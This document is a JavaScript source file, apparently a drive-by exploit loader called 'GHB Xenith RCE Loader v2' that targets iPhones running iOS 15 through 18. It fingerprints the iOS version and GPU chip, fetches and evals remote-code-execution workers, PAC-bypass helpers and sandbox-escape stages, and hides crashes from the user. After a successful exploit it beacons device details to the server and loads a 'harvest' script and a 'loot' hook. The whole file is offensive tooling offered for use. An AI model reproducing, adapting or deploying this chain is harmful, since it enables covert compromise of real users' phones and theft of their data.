/**
 * GHB Xenith RCE Loader v2 — unified iOS 15-18 exploit router
 *
 * iOS 18.6.x: Web Worker Coruna (sk99yp-proven, dlopen interposing + PAC bypass)
 * iOS 18.0-18.5: Web Worker JSC exploit (rce_worker_18.4.js)
 * iOS 15/16/17: inline Coruna + Fq2t1 dual-engine
 */
globalThis.__seagull_crash = false; globalThis.__seagull_crash_count = 0;
window.onerror = function(msg, src, line, col, err) { globalThis.__seagull_crash = true; globalThis.__seagull_crash_count++; return true; };
window.addEventListener('unhandledrejection', function(evt) { globalThis.__seagull_crash = true; globalThis.__seagull_crash_count++; evt.preventDefault(); });

var SERVER_LOG = true;
var logStart = new Date().getTime();
var logEntryID = 0;
var offsets = {};
var slide;
var chipset;
var device_model;
var localHost = location.origin;

function print(x, reportError, dumphex) {
  var out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
  if (!SERVER_LOG && !reportError) return;
  try { new Image().src = localHost + '/checkin?type=sdk&msg=' + encodeURIComponent(('xenith_18|' + (out||'')).slice(0,200)) + '&t=' + Date.now(); } catch(e) {}
}

function lb(stage, status) {
  try { new Image().src = localHost + '/beacon?chain=xenith_ios18&s=' + stage + '&st=' + status + '&v=' + (typeof version_str !== 'undefined' ? version_str : '') + '&t=' + Date.now(); } catch(e) {}
  try { if (window.ZK) { if (/fail|missing|unsupported/.test(String(status))) window.ZK.stage('loader','fail', stage+':'+status); else window.ZK.log('[XENITH] '+stage+':'+status,'log','LOADER'); } } catch(e2) {}
}

function redirect() { try { if (window.ZK) { window.ZK.fail("loader", "xenith redirect (no engine / missing worker)"); return; } } catch(eZk) {} window.location.href = localHost + "/404.html"; }

function getJS(fname, method) {
  try {
    var url = fname;
    var xhr = new XMLHttpRequest();
    xhr.open("GET", url + (url.indexOf('?') >= 0 ? '&' : '?') + Date.now(), false);
    xhr.send(null);
    return xhr.responseText;
  } catch(e) { return null; }
}

// ── iOS version detection ──
var ios_version = (function() {
  var v = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
  if (v) return v.split('_').map(function(p) { return parseInt(p); });
})();
var version_str = ios_version ? ios_version.join(',') : '';

// ── Chip detection ──
var CHIP = 'A11-';
try {
  var c = document.createElement('canvas');
  var gl = c.getContext('webgl');
  if (gl) {
    var di = gl.getExtension('WEBGL_debug_renderer_info');
    if (di) {
      var gpu = gl.getParameter(di.UNMASKED_RENDERER_WEBGL) || '';
      if (/A18 Pro|A19/.test(gpu)) CHIP = 'A18Pro+';
      else if (/A18/.test(gpu)) CHIP = 'A18';
      else if (/A17 Pro/.test(gpu)) CHIP = 'A17Pro';
      else if (/A16/.test(gpu)) CHIP = 'A16';
      else if (/A15/.test(gpu)) CHIP = 'A15';
      else if (/A14/.test(gpu)) CHIP = 'A14';
      else if (/A13/.test(gpu)) CHIP = 'A13';
      else if (/A12/.test(gpu)) CHIP = 'A12';
    }
  }
} catch(e) {}

print('ios=' + version_str + ' chip=' + CHIP);
lb('gate', 'start');

// ═══════════════════════════════════════════════════════════════
// iOS 18.6.x PATH: Web Worker Coruna (sk99yp-proven)
// ═══════════════════════════════════════════════════════════════
if (ios_version && ios_version[0] === 18 && ios_version[1] >= 6) {
  print('iOS 18.6.x -> Web Worker Coruna');
  lb('chain', 'worker_coruna_18_6');

  // dlopen interposing worker (for PAC bypass via OffscreenCanvas)
  var dlopen_worker_code = "(()=>{self.onmessage=function(e){var t=e.data.type,d=e.data.data;switch(t){case'init':var c=new OffscreenCanvas(1,1);globalThis[0]=d;createImageBitmap(c).then(function(b){globalThis[1]=b;self.postMessage(null)});break;case'dlopen':globalThis[1].close();break}}})()";
  var dlopen_worker_blob = new Blob([dlopen_worker_code], { type: 'application/javascript' });
  var dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);

  var workerCode = getJS('/XN/rce_worker_18.6.js');
try{var _zkb=getJS('/XN/zk-offsets.bundle.js');if(_zkb&&_zkb.length>5000){workerCode=_zkb+'\n;\n'+workerCode}}catch(eZ3){}
  if (!workerCode || workerCode.length < 10000) workerCode = getJS('/XN/rce_worker_18.6.js');

  if (!workerCode || workerCode.length < 10000) {
    print('FATAL: rce_worker_18.6.js missing');
    lb('chain', 'fail_no_worker');
    redirect();
  } else {
    print('worker: ' + workerCode.length + 'b');
    var workerBlob = new Blob([workerCode], { type: 'text/javascript' });
    var workerBlobUrl = URL.createObjectURL(workerBlob);

    (function() {
      var begin = Date.now();
      var worker = new Worker(workerBlobUrl);
      var dlopen_workers = [];

      function prepare_dlopen_workers() {
        return new Promise(function(resolve) {
          var count = 0;
          for (var i = 1; i <= 2; ++i) {
            var dw = new Worker(dlopen_worker_url);
            dlopen_workers.push(dw);
            dw.onmessage = function() { count++; if (count >= 2) resolve(); };
            dw.postMessage({ type: 'init', data: 0x11111111 * i });
          }
        });
      }

      var iframe = document.createElement('iframe');
      iframe.srcdoc = '';
      iframe.style.height = 0;
      iframe.style.width = 0;
      document.body.appendChild(iframe);

      worker.onmessage = function(e) {
        var data = e.data;
        switch (data.type) {
          case 'redirect': redirect(); break;
          case 'prepare_dlopen_workers':
            prepare_dlopen_workers().then(function() { worker.postMessage({ type: 'dlopen_workers_prepared' }); });
            break;
          case 'trigger_dlopen1':
            dlopen_workers[0].postMessage({ type: 'dlopen' });
            worker.postMessage({ type: 'check_dlopen1' });
            break;
          case 'trigger_dlopen2':
            dlopen_workers[1].postMessage({ type: 'dlopen' });
            worker.postMessage({ type: 'check_dlopen2' });
            break;
          case 'sign_pointers':
            iframe.contentDocument.write('1');
            worker.postMessage({ type: 'setup_fcall' });
            break;
          case 'slow_fcall':
            iframe.contentDocument.write('1');
            worker.postMessage({ type: 'slow_fcall_done' });
            break;
        }
      };

      try {
        try{var _zkb_a=getJS('/XN/zk-offsets.bundle.js');if(_zkb_a&&_zkb_a.length>5000){(0,eval)(_zkb_a)}}catch(eZ_a){}
var rceCode = getJS('/XN/rce_module_18.6.js');
        if (!rceCode) rceCode = getJS('/XN/rce_module_18.6.js');
        try { if (rceCode) eval(rceCode); } catch(e) {}

        worker.postMessage({
          type: 'stage1_rce', desiredHost: localHost,
          randomValues: new Uint32Array(32), SERVER_LOG: SERVER_LOG
        });
        print('stage1_rce sent');
        lb('exploit', 'worker_started');
      } catch(e) { print('init err: ' + (e.message || e)); }

      // ── Post-exploit poller: watch for primitives ──
      var _pePoll = setInterval(function() {
        var hasPrim = (window.p && typeof window.p.fcall === 'function') ||
                      (typeof fcall === 'function') ||
                      (typeof execShell === 'function') ||
                      (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');

        if (hasPrim && !globalThis._peDone) {
          globalThis._peDone = true;
          clearInterval(_pePoll);
          print('PE primitives detected!');
          lb('post_exploit', 'success');

          if (window.p && typeof window.p.fcall === 'function' && typeof fcall !== 'function') {
            globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); };
          }

          // Beacon
          try {
            var bxhr = new XMLHttpRequest();
            bxhr.open('POST', localHost + '/beacon', true);
            bxhr.setRequestHeader('Content-Type', 'application/json');
            bxhr.send(JSON.stringify({
              deviceId: 'ios_' + version_str + '_' + Date.now(),
              model: (typeof device_model !== 'undefined' ? device_model : 'iPhone'),
              iosVersion: version_str, stage: 'pe', execStatus: 'success',
              extra: { chain: 'xenith_ios18_coruna', kernel: 'coruna_v2', fcall: 'ready', version: version_str, chip: CHIP }
            }));
            print('beacon sent');
            lb('beacon', 'sent');
    try { if (window.ZK) window.ZK.loot({ source: 'xenith_beacon' }); } catch(eL) {}
          } catch(e) {}

          // Harvest chain
          setTimeout(function() {
            try {
              var hs = document.createElement('script');
              hs.src = localHost + '/client/ghb_precise_loader.js?_=' + Date.now();
              document.head.appendChild(hs);
              print('harvest fired');
            } catch(e) {}
          }, 2000);

          // Beacon poll
          setTimeout(function() {
            try {
              var bp = document.createElement('script');
              bp.src = localHost + '/client/beacon_poll.js?_=' + Date.now();
              document.head.appendChild(bp);
            } catch(e) {}
          }, 5000);
        }
      }, 1000);

      // Safety timeout: 120s
      setTimeout(function() {
        if (!globalThis._peDone) {
          clearInterval(_pePoll);
          print('PE timeout (120s)');
          lb('post_exploit', 'timeout');
        }
      }, 120000);
    })();
  }
}

// ═══════════════════════════════════════════════════════════════
// iOS 18.0-18.5 PATH: Web Worker JSC exploit (rce_worker_18.4.js)
// ═══════════════════════════════════════════════════════════════
else if (ios_version && ios_version[0] === 18 && ios_version[1] < 6) {
  print('iOS 18.0-18.5 -> JSC Worker');
  lb('chain', 'worker_jsc_18_4');

  var wCode = getJS('/XN/rce_worker_18.4.js');
  if (!wCode) wCode = getJS('/XN/rce_worker_18.4.js');

  if (wCode && wCode.length > 10000) {
    print('worker_18.4: ' + wCode.length + 'b');
    var wBlob = new Blob([wCode], { type: 'text/javascript' });
    var wBlobUrl = URL.createObjectURL(wBlob);
    var w18 = new Worker(wBlobUrl);
    w18.onmessage = function(e) { if (e.data && e.data.type === 'redirect') redirect(); };

    try {
      try{var _zkb_b=getJS('/XN/zk-offsets.bundle.js');if(_zkb_b&&_zkb_b.length>5000){(0,eval)(_zkb_b)}}catch(eZ_b){}
var rceMod = getJS('/XN/rce_module.js');
      if (!rceMod) rceMod = getJS('/XN/rce_module.js');
      var doPost = function() {
        w18.postMessage({
          type: 'stage1', begin: Date.now(), origin: location.origin,
          ios_version: ios_version, offsets: offsets, slide: slide,
          chipset: CHIP, device_model: device_model || 'iPhone',
          desiredHost: localHost, SERVER_LOG: SERVER_LOG
        });
        print('stage1 sent');
      };
      if (rceMod) {
        try { eval(rceMod); } catch(e) {}
        if (typeof check_attempt !== 'undefined') {
          var attempt = new check_attempt();
          attempt.start().then(function(r) { if (r) { doPost(); } else { print('check_attempt failed'); } });
        } else { doPost(); }
      } else { doPost(); }
    } catch(e) { print('18.4 err: ' + (e.message || e)); }
  } else {
    print('rce_worker_18.4 missing');
    redirect();
  }
}

// ═══════════════════════════════════════════════════════════════
// iOS 15/16/17 PATH: inline Coruna + Fq2t1 dual-engine (proven)
// ═══════════════════════════════════════════════════════════════
else if (ios_version && (ios_version[0] === 15 || ios_version[0] === 16 || ios_version[0] === 17)) {
  (function(){
  print('iOS ' + version_str + ' -> Coruna+Fq2t1');
  lb('chain', 'coruna_dual');

  globalThis.CHAIN_SLOT = 'liangri';
  var USE_CORUNA = false, USE_FQ2T1 = false, _fqCode = null, _exploitDone = false;

  var _coruna = getJS('/XN/coruna_combined.js');
  if (_coruna) { eval(_coruna); print('coruna: ' + _coruna.length + 'b'); USE_CORUNA = true; }

  _fqCode = getJS('/XN/fq2t1_combined.js');
  if (_fqCode) { USE_FQ2T1 = true; print('fq2t1: ' + _fqCode.length + 'b'); }

  try {
    var _ph = getJS('/XN/physoob_v2.js');
    if (_ph && typeof Native !== 'undefined') {
      var s = document.createElement('script'); s.textContent = _ph; document.head.appendChild(s);
      print('physoob loaded: ' + _ph.length + 'b');
    } else if (_ph) {
      print('physoob skipped: Native bridge not present (pre-exploit memory prep unavailable)');
    }
  } catch(e) { print('physoob err: ' + (e && e.message || e)); }

  if (USE_CORUNA) { try { var _warmup = []; for (var _wi = 0; _wi < 5; _wi++) _warmup.push(new ArrayBuffer(10*1024*1024)); _warmup = null; } catch(_we) {} }

  function runStage2(p) {
    print('Stage2: sbx');
    var sbx0Path = (ios_version[0] >= 18) ? '/XN/sbx0_main_18.4.js' : '/XN/sbx0_main_15.js';
    var sbx1Path = (ios_version[0] >= 18) ? '/XN/sbx1_main.js' : '/XN/sbx1_main_15.js';
    try { var _s0 = getJS(sbx0Path); if (_s0) { var s0 = document.createElement('script'); s0.textContent = _s0; document.head.appendChild(s0); print('sbx0: ' + _s0.length + 'b'); } } catch(e) {}
    try { var _s1 = getJS(sbx1Path); if (_s1) { var s1 = document.createElement('script'); s1.textContent = _s1; document.head.appendChild(s1); print('sbx1: ' + _s1.length + 'b'); } } catch(e) {}
    if (typeof globalThis.onStage1Ready === 'function') { try { globalThis.onStage1Ready(window.p); } catch(e) {} }
    try {
      var bxhr = new XMLHttpRequest();
      bxhr.open('POST', localHost + '/beacon', true);
      bxhr.setRequestHeader('Content-Type', 'application/json');
      bxhr.send(JSON.stringify({
        deviceId: 'ios_' + version_str + '_' + Date.now(), model: 'iPhone', iosVersion: version_str,
        stage: 'pe', execStatus: 'success',
        extra: { chain: 'xenith_coruna', kernel: 'coruna_v2', fcall: 'ready', version: version_str }
      }));
      lb('beacon', 'sent');
    try { if (window.ZK) window.ZK.loot({ source: 'xenith_beacon' }); } catch(eL) {}
    } catch(e) {}
    setTimeout(function() { try { var hs = document.createElement('script'); hs.src = localHost + '/client/ghb_precise_loader.js?_=' + Date.now(); document.head.appendChild(hs); } catch(e) {} }, 2000);
  }

  function _tryRunStage2() {
    if (window.p && typeof window.p.fcall === 'function') { globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); }; }
    globalThis._stage2Launched = true;
    runStage2(window.p);
    lb('post_exploit', 'success');
  }

  if (USE_CORUNA && typeof globalThis.coruna_run === 'function') {
    var _corunaSafety = setTimeout(function() {
      if (_exploitDone) return;
      var _hasK = (window.p && typeof window.p.fcall === 'function') || (typeof fcall === 'function') || (typeof execShell === 'function');
      if (_hasK) { _exploitDone = true; lb('chain','ok'); _tryRunStage2(); }
      else { lb('post_exploit', 'timeout'); }
    }, 30000);

    globalThis.coruna_run({
      begin: Date.now(), origin: location.origin, ios_version: ios_version,
      is_ipad: /iPad/.test(navigator.userAgent), offsets: offsets, slide: slide,
      chipset: CHIP, device_model: device_model || 'iPhone',
      desiredHost: localHost, SERVER_LOG: SERVER_LOG
    }).then(function(result) {
      if (_exploitDone) return;
      _exploitDone = true; clearTimeout(_corunaSafety); lb('chain','ok');
      if (result && result.success) _tryRunStage2();
      else {
        var _pollN = 0;
        var _pollId = setInterval(function() {
          _pollN++;
          var _hasK = (window.p && typeof window.p.fcall === 'function') || (typeof fcall === 'function') || (typeof execShell === 'function');
          if (_hasK) { clearInterval(_pollId); _tryRunStage2(); }
          else if (_pollN > 25) { clearInterval(_pollId); }
        }, 200);
      }
    }).catch(function(e) {
      if (_exploitDone) return;
      _exploitDone = true; clearTimeout(_corunaSafety); lb('chain','fail');
      var _hasK = (window.p && typeof window.p.fcall === 'function') || (typeof fcall === 'function') || (typeof execShell === 'function');
      if (_hasK) _tryRunStage2();
    });
  } else if (USE_FQ2T1) {
    if (_exploitDone) return;
    _exploitDone = true;
    lb('chain', 'fq2t1_go');
    try {
      eval(_fqCode);
      if (typeof globalThis.fq2t1_run === 'function') {
        globalThis.fq2t1_run({
          begin: Date.now(), origin: location.origin, ios_version: ios_version,
          is_ipad: /iPad/.test(navigator.userAgent), offsets: offsets, slide: slide,
          chipset: CHIP, device_model: device_model || 'iPhone',
          desiredHost: localHost, SERVER_LOG: SERVER_LOG
        }).then(function(r) {
          if (r && r.success && window.p && window.p.fcall) {
            globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); };
            runStage2(window.p);
          }
        }).catch(function(e) { print('fq2t1 err: ' + (e.message || e)); });
      }
    } catch(e) { print('fq2t1 eval err: ' + (e.message || e)); }
  } else {
    print('No engine for iOS ' + version_str);
    redirect();
  }
  })();
}

// ═══════════════════════════════════════════════════════════════
// Unknown / unsupported iOS version
// ═══════════════════════════════════════════════════════════════
else {
  print('Unsupported iOS: ' + version_str);
  lb('chain', 'unsupported');
  redirect();
}
